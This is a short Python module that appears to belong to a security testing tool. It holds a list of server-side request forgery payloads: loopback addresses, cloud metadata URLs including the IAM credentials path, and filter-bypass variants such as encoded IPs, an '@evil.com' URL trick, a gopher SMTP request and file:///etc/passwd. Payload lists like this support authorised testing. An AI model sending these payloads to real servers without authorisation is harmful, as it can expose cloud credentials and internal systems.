"""SSRF Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "basic": [
        "http://127.0.0.1", "http://localhost", "http://127.0.0.1:80",
        "http://127.0.0.1:22", "http://[::1]", "http://0.0.0.0",
    ],
    "cloud_metadata": [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
    ],
    "bypass": [
        "http://127.1", "http://0x7f.0x0.0x0.0x1", "http://2130706433",
        "http://127.0.0.1.nip.io", "http://127.0.0.1%2523@evil.com",
        "gopher://127.0.0.1:25/_MAIL%20FROM...", "file:///etc/passwd",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
